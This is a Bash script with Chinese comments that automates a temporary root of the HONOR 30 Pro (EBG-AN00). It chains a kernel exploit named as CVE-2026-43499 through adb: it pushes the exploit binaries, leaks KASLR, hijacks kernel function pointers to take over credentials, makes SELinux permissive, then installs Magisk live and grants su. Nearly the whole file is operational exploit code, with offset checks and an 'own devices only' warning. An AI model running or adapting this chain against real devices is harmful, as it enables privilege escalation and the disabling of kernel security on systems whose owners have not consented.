#!/usr/bin/env bash
# =============================================================================
# ebg-temproot.sh — EBG-AN00（荣耀 30 Pro）临时 root 一键脚本
#
#   设备: HONOR EBG-AN00 / HarmonyOS 4.2.0.121 / Linux 5.10.43 / Kirin 990
#   原理: CVE-2026-43499（futex-PI UAF -> rb_erase 8B 写 -> 劫持 ashmem_misc.fops
#         -> configfs 任意读写 -> cred 接管 -> hvc3 假 policydb 真 permissive）
#   产物: uid=0（shell 域）+ 可选 Magisk 31.1 live 安装（/debug_ramdisk/su）
#
#   环境: Windows 10/11 + Git Bash（bash 4+，需 cygpath）；adb 在 PATH
#         （或设 REPRO_ADB=<adb 路径>）；设备已开 USB 调试并授权本机；
#         python 可选，仅用于偏移自检，缺失则跳过比对；不需要 NDK/编译工具链；
#         磁盘预留约 1 GB（上游克隆 + Magisk payload）。
#
#   依赖: 本目录下 _ebg/IonStack-EBG-main（WM-BT/IonStack-EBG，GPL-3.0）
#         repro/bin/{cve-2026-43499,hu,slide-ebg.so} + repro/payload/（Magisk 31.1 payload）
#
#   用法:
#     bash ebg-temproot.sh                 # 重启 -> 提权 -> Magisk -> 自检
#     bash ebg-temproot.sh --no-reboot     # 本 boot 还没打过链时用
#     bash ebg-temproot.sh --no-magisk     # 只要临时 root，不装 Magisk
#     bash ebg-temproot.sh --no-lsposed    # 不自动拉起 LSPosed
#     bash ebg-temproot.sh --force-offsets # 跳过机型/内核 build 闸门（换固件调试时用）
#
#   兼容性（重要）:
#     偏移表绑定的是「内核 build」，不是「机型」。同型号 + 同固件 = 可直接用；
#     同型号但 OTA 升级过（内核重编）= 54 个偏移要重算，脚本会在闸门处拒绝，
#     避免白白打废一个 boot（每 boot 只有一次机会）。重算流程见 EBG-ADAPTATION.md §10。
#
#   注意: 每个 boot 只能成功打一次链；提权失败（CFI 未命中）必须重启再来，
#         单轮成功率约 50%。仅限自有设备。
# =============================================================================
set -u
export MSYS_NO_PATHCONV=1

HERE="$(cd "$(dirname "$0")" && pwd)"
# 本脚本给 adb 的远端路径是 /data/...，必须关掉 MSYS 路径改写；
# 但关掉之后传给 adb.exe 的本地源路径也得是 Windows 风格（/d/Desktop 它不认），
# 所以统一把工作目录转成 D:/... 的混合形式。
if command -v cygpath >/dev/null 2>&1; then HERE="$(cygpath -m "$HERE")"; fi
REPO="${EBG_REPO:-$HERE/_ebg/IonStack-EBG-main}"
ADB="${REPRO_ADB:-adb}"
# 探测可用的 Python 解释器（能成功执行并输出才算可用）；找不到则偏移未校验。
PY=""
for c in python python3 py; do
  if command -v "$c" >/dev/null 2>&1 && [ "$("$c" -c 'print(1)' 2>/dev/null)" = "1" ]; then
    PY="$c"; break
  fi
done
BIN="$REPO/repro/bin"
PAYLOAD="$REPO/repro/payload"
LOGDIR="$HERE/_ebg/run"
LOG="$LOGDIR/ebg_$(date +%Y%m%d_%H%M%S).log"
RDIR=/data/local/tmp/magisk-adb
SHELL_UID=2000

# ---- 兼容性基线：这份偏移表对应的内核 ----
# 换机/换固件时改这三个期望值，或直接用 --force-offsets 跳过闸门（不推荐）。
EXPECT_MODEL="${EXPECT_MODEL:-EBG-AN00}"
EXPECT_KREL="${EXPECT_KREL:-5.10.43}"
EXPECT_KVBUILD="${EXPECT_KVBUILD:-2025-11-27}"   # uname -v 里的 build 日期

# ---- 偏移自检锚点：符号 -> 相对 _text 的期望偏移（EBG-AN00 / 5.10.43 / 2025-11-27）----
ANCHORS="security_hook_heads:26209f8 ashmem_misc:3b030f8 ashmem_fops:2ed2bd0 init_cred:34a46a8 selinux_state:3e13ae8"

DO_REBOOT=1
DO_MAGISK=1
DO_LSPOSED=1
ALLOW_OFFSET_MISMATCH=0
for a in "$@"; do
  case "$a" in
    --no-reboot) DO_REBOOT=0 ;;
    --no-magisk) DO_MAGISK=0 ;;
    --no-lsposed) DO_LSPOSED=0 ;;
    --force-offsets) ALLOW_OFFSET_MISMATCH=1 ;;
    *) echo "未知参数: $a"; exit 2 ;;
  esac
done
mkdir -p "$LOGDIR"
cleanup(){
  rm -f "$LOGDIR"/_*.sh 2>/dev/null
  if command -v "$ADB" >/dev/null 2>&1; then
    "$ADB" shell 'rm -f /data/local/tmp/_hs.sh' >/dev/null 2>&1 || true
  fi
}
trap cleanup EXIT

say(){ printf '%s\n' "$*" | tee -a "$LOG"; }
step(){ say ""; say "==== $* ===="; }
dsh(){ "$ADB" shell "$@" 2>&1 | tr -d '\r'; }
uptime_s(){ dsh 'cut -d" " -f1 /proc/uptime' | cut -d. -f1; }
wait_boot(){ local bc=""; for i in $(seq 1 60); do bc=$(dsh getprop sys.boot_completed); [ "$bc" = "1" ] && break; sleep 5; done; echo "$bc"; }
# 设备端 hu 客户端：-c 单条命令；复杂命令走 -f 脚本文件（避免 Windows adb 吃引号）
hrun(){ "$ADB" shell "/data/local/tmp/hu -c \"$1\"" 2>&1 | tr -d '\r'; }
hfile(){ "$ADB" push "$1" /data/local/tmp/_hs.sh >/dev/null 2>&1 || { echo "!! 推送 $1 失败"; return 1; }; "$ADB" shell '/data/local/tmp/hu -f /data/local/tmp/_hs.sh' 2>&1 | tr -d '\r'; "$ADB" shell 'rm -f /data/local/tmp/_hs.sh' >/dev/null 2>&1 || true; }
# addr - text -> 纯十六进制偏移（64 位地址不能用 shell 算术）
hexdiff(){ [ -n "${1:-}" ] && [ -n "${2:-}" ] && [ -n "${PY:-}" ] || return 1; "$PY" -c "import sys;print('%x'%(int(sys.argv[1],16)-int(sys.argv[2],16)))" "$1" "$2" 2>/dev/null; }
# uname -v 的原始格式是 "#1 SMP PREEMPT Thu Nov 27 14:40:58 CST 2025"，
# 归一化成 2025-11-27 再比对（别按 ISO 直接 match，格式对不上）
kbuild_iso(){
  printf '%s\n' "${1:-}" | awk '{
    for(i=1;i<=NF;i++){
      if($i ~ /^(Jan|Feb|Mar|Apr|May|Jun|Jul|Aug|Sep|Oct|Nov|Dec)$/){mm=$i; dd=$(i+1)}
      if($i ~ /^20[0-9][0-9]$/){yy=$i}
    }
    split("Jan Feb Mar Apr May Jun Jul Aug Sep Oct Nov Dec",M," ")
    n=0; for(j=1;j<=12;j++) if(M[j]==mm) n=j
    if(n>0 && yy!="" && dd!="") printf "%s-%02d-%02d\n", yy, n, dd+0
  }'
}

say "日志: $LOG"
command -v "$ADB" >/dev/null 2>&1 || { say "!! 找不到 adb（可用 REPRO_ADB 指定）"; exit 2; }
# 用 -f 不用 -x：从 zip 解压的二进制在 Windows 上没有执行位，主机执行位无意义，
# 真正生效的是推上去之后的 chmod 755
[ -f "$BIN/cve-2026-43499" ] || { say "!! 缺少 $BIN/cve-2026-43499（先准备 _ebg/IonStack-EBG-main）"; exit 2; }

step "0/6 检查设备"
"$ADB" kill-server >/dev/null 2>&1; "$ADB" start-server >/dev/null 2>&1
st=""; for i in $(seq 1 30); do st=$("$ADB" get-state 2>/dev/null | tr -d '\r'); [ "$st" = "device" ] && break; sleep 2; done
[ "$st" = "device" ] || { say "!! adb 看不到设备"; exit 2; }
DEV_MODEL=$(dsh getprop ro.product.model)
DEV_DID=$(dsh getprop ro.build.display.id)
DEV_KREL=$(dsh uname -r)
DEV_KV=$(dsh uname -v)
say "型号=$DEV_MODEL 版本=$DEV_DID"
say "内核=$DEV_KREL  build=$DEV_KV"

# 闸门：偏移表跟着内核 build 走，同型号不同固件也必须重算
GATE_FAIL=0
case "$DEV_MODEL" in
  *"$EXPECT_MODEL"*) ;;
  *) GATE_FAIL=1; say "!! 型号不是 $EXPECT_MODEL（本表只对荣耀 30 Pro 有效）" ;;
esac
[ "$DEV_KREL" = "$EXPECT_KREL" ] || { GATE_FAIL=1; say "!! 内核版本 $DEV_KREL != 期望 $EXPECT_KREL"; }
DEV_KISO=$(kbuild_iso "$DEV_KV")
if [ -z "${DEV_KISO:-}" ]; then
  GATE_FAIL=1; say "!! 内核 build 日期解析失败（uname -v: $DEV_KV）"
elif [ "$DEV_KISO" != "$EXPECT_KVBUILD" ]; then
  GATE_FAIL=1; say "!! 内核 build=$DEV_KISO != 期望 $EXPECT_KVBUILD（OTA 换过内核，偏移需重算）"
else
  say "内核 build=$DEV_KISO（与基线一致）"
fi
if [ "$GATE_FAIL" = "1" ]; then
  if [ "$ALLOW_OFFSET_MISMATCH" = "0" ]; then
    say ""
    say "拒绝执行：这份 target.h 绑定的内核与当前设备不一致。"
    say "  - 同型号同固件：请确认是不是 OTA 升过级（对比 uname -v 的 build 日期）"
    say "  - 要重算偏移：见 EBG-ADAPTATION.md §10（需 OTA 里的 kernel 镜像离线解 kallsyms）"
    say "  - 明知风险仍要试：加 --force-offsets"
    exit 5
  fi
  say "（--force-offsets：跳过闸门，继续）"
fi

if [ "$DO_REBOOT" = "1" ]; then
  step "1/6 重启（每个 boot 只允许一次链）"
  "$ADB" reboot; sleep 30
  say "boot_completed=$(wait_boot) uptime=$(uptime_s)s"
  # 开机即打（uptime 20-30s）时 fd 表还很空，历史上有连续 CFI 未命中的情况；
  # 静置一会儿再打，条件更接近成功样本。SETTLE=0 可关掉。
  SETTLE="${SETTLE:-45}"
  if [ "$SETTLE" -gt 0 ] 2>/dev/null; then
    say "静置 ${SETTLE}s 等系统稳定..."
    sleep "$SETTLE"
    say "uptime=$(uptime_s)s 开始"
  fi
else
  step "1/6 跳过重启（uptime=$(uptime_s)s）"
fi

step "2/6 推二进制 + 泄露 KASLR"
"$ADB" push "$BIN/cve-2026-43499" /data/local/tmp/cve_ebg.so >/dev/null || exit 3
"$ADB" push "$BIN/hu" /data/local/tmp/hu >/dev/null || exit 3
"$ADB" push "$BIN/slide-ebg.so" /data/local/tmp/slideonly.so >/dev/null || exit 3
dsh 'chmod 755 /data/local/tmp/cve_ebg.so /data/local/tmp/hu /data/local/tmp/slideonly.so; rm -f /data/local/tmp/exp.log /data/local/tmp/slideout.log'
POISON=/data/local/tmp/.cve_miscfops_poison
if [ "$(dsh "test -e $POISON && echo YES || echo NO")" = "YES" ]; then
  CUR_BOOT=$(dsh 'cat /proc/sys/kernel/random/boot_id' | tr -d '[:space:]')
  OLD_BOOT=$(dsh "cat $POISON 2>/dev/null" | tr -d '[:space:]')
  if [ -z "$CUR_BOOT" ] || [ -z "$OLD_BOOT" ]; then
    say "!! 检测到 poison 残留（$POISON），但无法读取 boot_id（当前='${CUR_BOOT}' 残留='${OLD_BOOT}'）"
    say "!! 无法确认是否本 boot 已打过链，保守中止；请先重启设备再重跑（不会删除该文件）"
    exit 4
  fi
  if [ "$CUR_BOOT" = "$OLD_BOOT" ]; then
    say "!! 本 boot 已打过链（poison 残留 boot_id 与当前一致），继续只会在 panic 边缘反复失败"
    say "!! 请先重启设备再重跑（不会删除该文件）"
    exit 4
  fi
  say "清理上次 boot 的 poison 残留（boot_id 与当前不同）"
  dsh "rm -f $POISON"
  if [ "$(dsh "test -e $POISON && echo YES || echo NO")" = "YES" ]; then
    say "!! poison 残留清理失败，请手动删除 $POISON 后重启重试"
    exit 4
  fi
fi
dsh 'cd /data/local/tmp; HKIP_GATE_PATH_ENV=/data/local/tmp/.hkip_oc FOPS_PAGE_DRY_RUN=1 LD_PRELOAD=/data/local/tmp/slideonly.so /system/bin/true > /data/local/tmp/slideout.log 2>&1'
BASE=$(dsh 'grep -a "slide-kaslr-ok" /data/local/tmp/slideout.log' | tail -1 | sed -n 's/.*base=\([0-9a-f]*\).*/\1/p')
say "slide base=${BASE:-<空>}"
[ -n "${BASE:-}" ] || { say "!! KASLR 泄露失败（tracefs 被占/内核不匹配）"; exit 3; }

step "3/6 内核提权"
ENV="LD_PRELOAD=/data/local/tmp/cve_ebg.so EXP_LOG=1 ROOTSVC=1 SVC_SID=73 SVC_FINAL_INIT=1 \
SVC_CTX_NAME=off EXPLOIT_ATTEMPTS=2 SVC_PERM=1 SKIP_CGROUP=1 SKIP_HU=1 NO_KEEPER=1 \
SLIDE_BASE=0x$BASE /system/bin/true"
"$ADB" shell "cd /data/local/tmp; nohup setsid sh -c '$ENV' > /data/local/tmp/run.out 2>&1 < /dev/null & echo launched" >/dev/null
ROOT_OK=0
for i in $(seq 1 72); do
  sleep 5
  R=$(hrun 'id')
  case "$R" in *uid=0*) ROOT_OK=1; say "root OK @ $((i*5))s: $R"; break ;; esac
done
if [ "$ROOT_OK" != "1" ]; then
  say "!! 提权失败（CFI 未命中）。日志尾："
  dsh 'tail -c 1500 /data/local/tmp/run.out' | tail -20 | tee -a "$LOG"
  say "!! 同一 boot 不能再打，请直接重跑本脚本（会重启）"
  exit 4
fi

step "4/6 能力 + 偏移自检（permissive / kallsyms 5 符号）"
{
  printf '%s\n' '#!/system/bin/sh'
  printf '%s\n' 'echo "id=$(id)"'
  printf '%s\n' 'mkdir -p /data/local/tmp/mtc && mount -t tmpfs none /data/local/tmp/mtc && echo MOUNT_OK && umount /data/local/tmp/mtc; rmdir /data/local/tmp/mtc 2>/dev/null'
  printf '%s\n' 'OLD_KPTR=$(cat /proc/sys/kernel/kptr_restrict 2>/dev/null)'
  printf '%s\n' '[ -n "$OLD_KPTR" ] && echo 0 > /proc/sys/kernel/kptr_restrict'
  printf '%s\n' "trap '[ -n \"\$OLD_KPTR\" ] && echo \"\$OLD_KPTR\" > /proc/sys/kernel/kptr_restrict' EXIT"
  printf '%s\n' "echo \"TEXT=\$(grep -m1 ' _text\$' /proc/kallsyms | cut -d' ' -f1)\""
  for kv in $ANCHORS; do
    n=${kv%%:*}
    printf '%s\n' "echo \"SYM $n \$(grep -m1 ' $n\$' /proc/kallsyms | cut -d' ' -f1)\""
  done
} > "$LOGDIR/_selfcheck.sh"
SC=$(hfile "$LOGDIR/_selfcheck.sh") || { say "!! 推送/执行自检脚本失败（exit 3）：$SC"; exit 3; }
say "$SC"

TEXT=$(printf '%s\n' "$SC" | sed -n 's/^TEXT=//p' | head -1)
MATCH=0; TOTAL=0; VERIFIED=0
if [ -z "${PY:-}" ]; then
  say "!! 无可用 Python 解释器（python/python3/py 均不可用），偏移未校验（原值见上，人工核对 EBG-ADAPTATION.md §9）"
elif [ -z "${TEXT:-}" ] || [ "$TEXT" = "0000000000000000" ]; then
  say "!! 拿不到 _text（kallsyms 仍受限），偏移未校验"
else
  VERIFIED=1
  say "偏移自检（_text=0x$TEXT）:"
  for kv in $ANCHORS; do
    n=${kv%%:*}; exp=${kv##*:}
    addr=$(printf '%s\n' "$SC" | awk -v s="$n" '$1=="SYM" && $2==s {print $3; exit}')
    off=$(hexdiff "$addr" "$TEXT"); off=${off#-}
    TOTAL=$((TOTAL+1))
    if [ -n "$off" ] && [ $((16#$off)) -eq $((16#$exp)) ]; then
      MATCH=$((MATCH+1)); say "  $(printf '%-22s' "$n") 0x$off  MATCH"
    else
      say "  $(printf '%-22s' "$n") ${off:+0x$off}  MISMATCH（期望 0x$exp）"
    fi
  done
fi
if [ "$VERIFIED" = "1" ] && [ "$TOTAL" -gt 0 ] && [ "$MATCH" -eq "$TOTAL" ]; then
  say "偏移自检: $MATCH/$TOTAL MATCH —— 与基线内核一致"
elif [ "$VERIFIED" = "1" ]; then
  say "偏移自检: $MATCH/${TOTAL:-?} —— 本表与当前内核不一致"
  if [ "$ALLOW_OFFSET_MISMATCH" = "0" ] && [ "$DO_MAGISK" = "1" ]; then
    say "!! 跳过 Magisk 安装（偏移与基线不一致时继续写内核风险高）；要强行继续加 --force-offsets"
    DO_MAGISK=0
  fi
else
  say "偏移自检: 未校验（未执行符号比对）"
  if [ "$ALLOW_OFFSET_MISMATCH" = "0" ] && [ "$DO_MAGISK" = "1" ]; then
    say "!! 跳过 Magisk 安装（偏移未校验，无法确认与当前内核一致）；要强行继续加 --force-offsets"
    DO_MAGISK=0
  fi
fi

step "5/6 Magisk 31.1 live 安装 + su 授权"
MAG=""
if [ "$DO_MAGISK" = "1" ]; then
  dsh "mkdir -p $RDIR/assets"
  for f in magisk magisk32 magiskboot magiskinit magiskpolicy busybox; do
    "$ADB" push "$PAYLOAD/magisk-payload/arm64-v8a/$f" "$RDIR/$f" >/dev/null 2>&1
  done
  for f in addon.d.sh app_functions.sh boot_patch.sh module_installer.sh uninstaller.sh util_functions.sh; do
    "$ADB" push "$PAYLOAD/magisk-payload/assets/$f" "$RDIR/assets/$f" >/dev/null 2>&1
  done
  "$ADB" push "$PAYLOAD/magisk-43499-device.sh" "$RDIR/setup.sh" >/dev/null 2>&1
  printf '%s\n' '#!/system/bin/sh' \
    "chmod -R 755 $RDIR" \
    'mkdir -p /dev/.hagisk_dev && chmod 700 /dev/.hagisk_dev && chown 0:0 /dev/.hagisk_dev' \
    "setsid sh $RDIR/setup.sh up > /data/local/tmp/oc_setup.log 2>&1 < /dev/null &" \
    'echo LAUNCHED' > "$LOGDIR/_launch_setup.sh"
  LSOUT=$(hfile "$LOGDIR/_launch_setup.sh") || { say "!! 推送/执行 Magisk 启动脚本失败（exit 3）：$LSOUT"; exit 3; }
  say "$LSOUT"
  LAST=""
  # 注意：magiskd 还没起来时 magisk -v 会打印 "Cannot connect to daemon..."，
  # 那不是成功值；只认 "31.1:MAGISK:R" 这种版本行。
  for i in $(seq 1 30); do
    sleep 5
    LAST=$(dsh '/debug_ramdisk/magisk -v' | head -1)
    case "$LAST" in
      *:MAGISK:*) MAG="$LAST"; break ;;
    esac
  done
  if [ -n "$MAG" ]; then say "magisk=$MAG"; else say "magisk=<空>（最后输出: $LAST）"; fi
  if [ -n "$MAG" ]; then
    # 用带引号的 heredoc 生成，避免 set -u 下 $M 被本机 shell 展开（曾经报 M: unbound variable）
    cat > "$LOGDIR/_su_grant.sh" <<'EOS'
#!/system/bin/sh
M=/debug_ramdisk/magisk
$M --sqlite "INSERT OR REPLACE INTO policies(uid,policy,until,logging,notification) VALUES(__UID__,2,0,1,1)"
$M --sqlite "SELECT uid,policy FROM policies"
EOS
    sed -i "s/__UID__/$SHELL_UID/" "$LOGDIR/_su_grant.sh"
    GRANTOUT=$(hfile "$LOGDIR/_su_grant.sh") || { say "!! 推送/执行 su 授权脚本失败（exit 3）：$GRANTOUT"; exit 3; }
    say "$GRANTOUT"
  else
    say "!! Magisk 安装失败，看 /data/local/tmp/oc_setup.log"
  fi
else
  say "跳过（--no-magisk）"
fi

step "6/6 自检"
SU_ID=$(dsh 'su -c id')
say "su      : $SU_ID"
say "magisk  : $(dsh '/debug_ramdisk/magisk -v')"
say "permiss.: $(dsh 'su -c "mkdir -p /data/local/tmp/mtc && mount -t tmpfs none /data/local/tmp/mtc && echo MOUNT_OK && umount /data/local/tmp/mtc; rmdir /data/local/tmp/mtc 2>/dev/null"')"
say "hu      : $(hrun 'id')"

LSP_ROOT_OK=0
case "$SU_ID" in *uid=0*) LSP_ROOT_OK=1 ;; esac
if [ "$DO_LSPOSED" = "1" ] && [ "$DO_MAGISK" = "1" ] && [ -n "$MAG" ] && [ "$LSP_ROOT_OK" = "1" ]; then
  step "LSPosed 拉起"
  MOD_OK=$(hrun "test -f /data/adb/modules/zygisk_lsposed/service.sh && [ ! -e /data/adb/modules/zygisk_lsposed/disable ] && [ ! -e /data/adb/modules/zygisk_lsposed/remove ] && echo YES || echo NO")
  if [ "$MOD_OK" = "YES" ]; then
    LSP_LOCAL="$HERE/ebg-lsposed.sh"
    if [ -f "$LSP_LOCAL" ]; then
      if "$ADB" push "$LSP_LOCAL" /data/local/tmp/ebg-lsposed.sh >/dev/null 2>&1; then
        ROOT_DIR=/data/local/tmp/ebg-root
        COPY_CMD="mkdir -p $ROOT_DIR && chmod 700 $ROOT_DIR && chown 0:0 $ROOT_DIR && cp /data/local/tmp/ebg-lsposed.sh $ROOT_DIR/ebg-lsposed.sh && chmod 700 $ROOT_DIR/ebg-lsposed.sh && chown 0:0 $ROOT_DIR/ebg-lsposed.sh && rm -f /data/local/tmp/ebg-lsposed.sh && echo LSP_COPY_OK"
        COPY_OUT=$(hrun "$COPY_CMD")
        dsh 'rm -f /data/local/tmp/ebg-lsposed.sh' >/dev/null 2>&1
        case "$COPY_OUT" in
          *LSP_COPY_OK*)
            LO=$(hrun "sh $ROOT_DIR/ebg-lsposed.sh")
            say "$LO"
            case "$LO" in
              *"已触发"*|*"跳过重启"*|*"已在运行"*)
                LSP_OK=0
                ST=""
                for i in $(seq 1 12); do
                  sleep 3
                  ST=$(hrun "sh $ROOT_DIR/ebg-lsposed.sh --status")
                  case "$ST" in
                    *"桥接: 已连接"*) LSP_OK=1; break ;;
                  esac
                done
                say "$ST"
                if [ "$LSP_OK" = "1" ]; then
                  say "LSPosed 已拉起"
                else
                  say "!! LSPosed 未确认就绪（看上方日志；root/Magisk 不受影响）"
                fi
                ;;
              *)
                say "!! LSPosed 启动失败（见上方输出）"
                ;;
            esac
            ;;
          *)
            say "!! 准备 LSPosed 脚本失败：$COPY_OUT"
            ;;
        esac
      else
        say "!! 推送 ebg-lsposed.sh 失败，跳过 LSPosed"
      fi
    else
      say "!! 找不到 $LSP_LOCAL，跳过 LSPosed"
    fi
  else
    say "未安装/已禁用 Zygisk LSPosed 模块，跳过"
  fi
else
  if [ "$DO_LSPOSED" = "0" ]; then
    say "跳过 LSPosed（--no-lsposed）"
  else
    say "跳过 LSPosed（Magisk/su 未就绪或 --no-magisk）"
  fi
fi

say ""
say "== 完成（$LOG）=="
say "重启后 root/Magisk 全部消失（内存态），重跑本脚本即可。"
